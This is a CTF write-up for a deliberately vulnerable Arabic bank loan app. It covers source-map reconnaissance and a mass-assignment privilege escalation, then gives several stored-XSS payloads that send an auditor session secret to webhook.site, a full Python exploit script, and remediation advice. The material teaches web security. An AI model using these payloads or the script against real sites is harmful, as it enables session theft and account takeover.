# 🏦 Inzak Bank CTF Challenge - Complete Writeup

## نظام إنزاك لإدارة القروض البنكية
### Hard Difficulty - Three-Stage Attack Chain

---

## 📋 Challenge Overview

**Target:** Bank Loan Management System (Arabic RTL)  
**Difficulty:** Hard  
**Flag Format:** `FLAG{...}`  
**Technologies:** Next.js 14, Tailwind CSS, TypeScript, SQLite (sql.js), UUID

### Attack Chain Summary
1. **Stage 1:** Source Map Analysis → Discover hidden API parameters
2. **Stage 2:** Mass Assignment → Escalate privileges to Internal Reviewer
3. **Stage 3:** Stored XSS via Sanitization Bypass → Steal Auditor Token (Flag)

---

## 🔍 Stage 1: Reconnaissance & Information Leakage

### Vulnerability: Production Source Maps Enabled

When you load the application, open Browser DevTools (F12) → Network tab.

Look for JavaScript files being loaded:
```
/_next/static/chunks/app/apply/page-[hash].js
```

**Key Discovery:** Source map files are accessible:
```
/_next/static/chunks/app/apply/page-[hash].js.map
```

### Exploitation Steps

1. **Find the source map URL:**
   - Open any `.js` file in DevTools → Sources tab
   - Look for `//# sourceMappingURL=` comment at the bottom
   - Or directly access: `/_next/static/chunks/*.js.map`

2. **Decode the source map:**
   - Use a tool like [source-map-visualization](https://sokra.github.io/source-map-visualization/)
   - Or use browser DevTools which automatically loads source maps

3. **Discover hidden properties in `src/lib/store.ts`:**

```typescript
export interface LoanApplication {
  // Public fields (shown in UI)
  applicantName: string;
  nationalId: string;
  loanAmount: number;
  // ... other fields

  // Hidden fields - discovered via source map analysis
  internalReviewerStatus?: boolean;  // 🎯 TARGET: Grants privileged access
  adminOverride?: boolean;           // Red herring
  debugMode?: boolean;               // Red herring
}
```

4. **Also discover the flawed sanitization logic:**

```typescript
export function sanitizeReviewerNotes(input: string): string {
  // Blocks: <script>, javascript:, onclick, onmouseover
  // MISSES: onerror, onload, onfocus, onblur, etc!
}
```

### Stage 1 Complete! 
**Intel Gathered:**
- Hidden parameter: `internalReviewerStatus`
- Flawed sanitization misses: `onerror`, `onload`, `onfocus`

---

## 🔓 Stage 2: Privilege Escalation via Mass Assignment

### Vulnerability: API Accepts Unvalidated Properties

The `/api/applications/submit` endpoint spreads the entire request body:

```typescript
const application: LoanApplication = {
  ...data,  // VULNERABLE: accepts all properties
  id,
  status: 'pending',
  createdAt: new Date().toISOString(),
} as LoanApplication;
```

### Exploitation Steps

1. **Intercept the normal application submission** (using Burp Suite or browser DevTools)

2. **Modify the request body to include the hidden property:**

```bash
curl -X POST https://target.com/api/applications/submit \
  -H "Content-Type: application/json" \
  -d '{
    "applicantName": "هاكر الأمن",
    "nationalId": "1234567890",
    "loanAmount": 50000,
    "loanPurpose": "تمويل شخصي",
    "monthlyIncome": 10000,
    "employmentStatus": "موظف حكومي",
    "phoneNumber": "+966500000000",
    "email": "hacker@test.com",
    "internalReviewerStatus": true
  }'
```

3. **Response confirms privilege escalation:**

```json
{
  "success": true,
  "message": "تم تقديم الطلب بنجاح",
  "id": "a1b2c3d4-e5f6-7890-abcd-ef1234567890",  // UUID format
  "status": "pending",
  "internalReviewerStatus": true  // 🎯 Privilege granted!
}
```

4. **Access your application page:**
   Navigate to `/application/a1b2c3d4-e5f6-7890-abcd-ef1234567890`
   
   You now see the **"ملاحظات المراجع الداخلي" (Internal Reviewer Notes)** section!

### Stage 2 Complete!
**Access Gained:** Internal Reviewer privileges with ability to add notes

---

## 💉 Stage 3: Stored XSS via Sanitization Bypass

### Vulnerability: Incomplete HTML Sanitization

The sanitizer blocks:
- `<script>` tags
- `javascript:` protocol
- `onclick` handler
- `onmouseover` handler

**But MISSES:**
- `onerror`
- `onload`
- `onfocus`
- `onblur`
- And many more!

### Working XSS Payloads

**Option 1: IMG onerror (Most Reliable)**
```html
<img src=x onerror="fetch('https://webhook.site/YOUR-UUID?flag='+document.getElementById('auditor-session-secret').value)">
```

**Option 2: SVG onload**
```html
<svg onload="fetch('https://webhook.site/YOUR-UUID?flag='+document.getElementById('auditor-session-secret').value)">
```

**Option 3: Input autofocus + onfocus**
```html
<input onfocus="fetch('https://webhook.site/YOUR-UUID?f='+document.getElementById('auditor-session-secret').value)" autofocus>
```

**Option 4: Body onload (if body tag allowed)**
```html
<body onload="new Image().src='https://webhook.site/YOUR-UUID?f='+document.getElementById('auditor-session-secret').value">
```

**Option 5: Details/Summary ontoggle**
```html
<details open ontoggle="fetch('https://webhook.site/YOUR-UUID?f='+document.getElementById('auditor-session-secret').value)"><summary>Click</summary></details>
```

### Exploitation Steps

1. **Set up your webhook:**
   - Go to https://webhook.site
   - Copy your unique URL: `https://webhook.site/abc123-def456...`

2. **Inject XSS payload via Reviewer Notes:**
   
   In the "ملاحظات المراجع الداخلي" textarea, enter:
   ```html
   مراجعة الطلب تمت <img src=x onerror="fetch('https://webhook.site/YOUR-UUID?flag='+document.getElementById('auditor-session-secret').value)">
   ```

3. **Save the notes**

4. **Trigger the bot (simulate auditor visit):**

   ```bash
   curl -X POST https://target.com/api/bot/visit \
     -H "Content-Type: application/json" \
     -d '{
       "applicationId": "a1b2c3d4-e5f6-7890-abcd-ef1234567890",
       "webhookUrl": "https://webhook.site/YOUR-UUID"
     }'
   ```

5. **Or navigate to the auditor view directly:**
   `/bank-ops/auditor-view/a1b2c3d4-e5f6-7890-abcd-ef1234567890`

6. **Check your webhook for the flag!**

### Stage 3 Complete!

---

## 🚩 FLAG

```
FLAG{1NZ4K_B4NK_XSS_M4ST3R_2024_AR4B1C_RTL}
```

---

## 🛠️ Complete Exploit Script

```python
#!/usr/bin/env python3
"""
Inzak Bank CTF - Complete Exploit Chain
"""

import requests
import sys

BASE_URL = "http://localhost:3000"  # Change to target
WEBHOOK_URL = "https://webhook.site/YOUR-UUID"  # Your webhook

def exploit():
    print("[*] Stage 1: Source maps already analyzed, hidden param discovered")
    print("    → internalReviewerStatus: boolean")
    print()
    
    # Stage 2: Mass Assignment
    print("[*] Stage 2: Exploiting Mass Assignment...")
    
    payload = {
        "applicantName": "المختبر الأمني",
        "nationalId": "9876543210",
        "loanAmount": 100000,
        "loanPurpose": "تمويل مشروع تجاري",
        "monthlyIncome": 15000,
        "employmentStatus": "صاحب عمل حر",
        "phoneNumber": "+966599999999",
        "email": "exploit@test.com",
        "internalReviewerStatus": True  # Hidden property injection!
    }
    
    r = requests.post(f"{BASE_URL}/api/applications/submit", json=payload)
    data = r.json()
    
    if data.get("internalReviewerStatus"):
        app_id = data["id"]
        print(f"    ✓ Privilege escalation successful!")
        print(f"    → Application ID: {app_id}")
    else:
        print("    ✗ Mass assignment failed")
        sys.exit(1)
    
    print()
    
    # Stage 3: XSS Injection
    print("[*] Stage 3: Injecting XSS payload...")
    
    xss_payload = f'''
    <img src=x onerror="fetch('{WEBHOOK_URL}?flag='+document.getElementById('auditor-session-secret').value)">
    '''
    
    r = requests.patch(
        f"{BASE_URL}/api/applications/{app_id}",
        json={"reviewerNotes": xss_payload}
    )
    
    if r.json().get("success"):
        print("    ✓ XSS payload injected!")
    else:
        print("    ✗ Injection failed")
        sys.exit(1)
    
    print()
    
    # Trigger bot
    print("[*] Triggering bot visit...")
    
    r = requests.post(
        f"{BASE_URL}/api/bot/visit",
        json={"applicationId": app_id, "webhookUrl": WEBHOOK_URL}
    )
    
    result = r.json()
    
    if result.get("flag"):
        print(f"    ✓ XSS executed successfully!")
        print()
        print("=" * 50)
        print(f"🚩 FLAG: {result['flag']}")
        print("=" * 50)
    else:
        print(f"    → Bot response: {result}")
        print("    Check your webhook for the flag!")

if __name__ == "__main__":
    exploit()
```

---

## 🔒 Remediation Guide

### Fix Stage 1: Disable Production Source Maps
```javascript
// next.config.ts
const nextConfig = {
  productionBrowserSourceMaps: false,  // Default: false
};
```

### Fix Stage 2: Validate and Whitelist Input Fields
```typescript
// Use explicit property picking instead of spreading
const allowedFields = ['applicantName', 'nationalId', 'loanAmount', ...];
const sanitizedData = pick(body, allowedFields);
const application = createApplication(sanitizedData);
```

### Fix Stage 3: Use Proper HTML Sanitization
```typescript
import DOMPurify from 'dompurify';

// Server-side
import { JSDOM } from 'jsdom';
const window = new JSDOM('').window;
const purify = DOMPurify(window);

function sanitizeHTML(input: string): string {
  return purify.sanitize(input, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
    ALLOWED_ATTR: []  // No attributes = no event handlers
  });
}
```

---

## 📚 Learning Resources

- [OWASP Mass Assignment](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)
- [OWASP XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Source Maps Security](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/01-Information_Gathering/05-Review_Webpage_Content_for_Information_Leakage)
- [DOMPurify](https://github.com/cure53/DOMPurify)

---

**Challenge Created By:** Security Team  
**Difficulty:** Hard  
**Category:** Web Security, XSS, Mass Assignment, Information Disclosure
